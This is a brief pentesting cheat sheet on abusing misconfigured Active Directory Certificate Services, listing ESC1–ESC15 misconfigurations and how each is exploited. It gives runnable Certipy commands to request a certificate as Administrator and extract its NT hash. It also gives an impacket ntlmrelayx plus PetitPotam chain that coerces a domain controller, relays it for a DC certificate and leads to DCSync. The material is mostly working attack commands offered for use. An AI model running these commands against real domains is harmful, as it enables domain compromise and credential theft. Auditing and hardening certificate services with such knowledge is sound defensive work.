# ADCS Abuse — ESC1 through ESC15

### Enumeration

```bash
certipy find -u user@corp.local -p pass -dc-ip 10.0.0.1 -vulnerable -stdout
```

### Common Misconfigurations

| ID | Misconfig | Exploitation |
|----|-----------|--------------|
| ESC1 | Client Auth + ENROLLEE_SUPPLIES_SUBJECT | Request cert with arbitrary UPN |
| ESC2 | Any Purpose EKU | Request cert valid for any use |
| ESC3 | Enrollment Agent | Request agent cert, then on-behalf-of any user |
| ESC4 | Vulnerable template ACL | Modify template to ESC1 |
| ESC6 | EDITF_ATTRIBUTESUBJECTALTNAME2 on CA | SAN injection on any template |
| ESC7 | Vulnerable CA ACL (ManageCA) | Approve own pending requests |
| ESC8 | Web Enrollment HTTP + no EPA | NTLM relay → cert |
| ESC9 | No security extension + UPN | UPN spoofing post-account-rename |
| ESC10 | StrongCertificateBindingEnforcement weak | UPN spoofing without rename |
| ESC11 | RPC unprotected (no ICertPassage IF_ENFORCEENCRYPTICERTREQUEST) | Relay over RPC |
| ESC13 | Issuance policy linked to group | Cert grants group membership |
| ESC14 | altSecurityIdentities write | Map attacker cert to admin |
| ESC15 | EKUwu — schema v1 templates | Inject EKU at request time |

### ESC1 Exploitation

```bash
# Request cert as Administrator
certipy req -u user@corp.local -p pass -ca CORP-CA -template VulnTemplate \
  -upn administrator@corp.local

# Use cert to get TGT and NT hash via UnPAC-the-Hash
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
```

### ESC8 (Web Enrollment Relay)

```bash
# Coerce any DC, relay to ADCS Web Enrollment, request DC cert
impacket-ntlmrelayx -t http://ca/certsrv/certfnsh.asp \
  --adcs --template DomainController &
PetitPotam.py attacker-ip dc.corp.local
# Result: cert for DC$ → TGT → DCSync
```

---
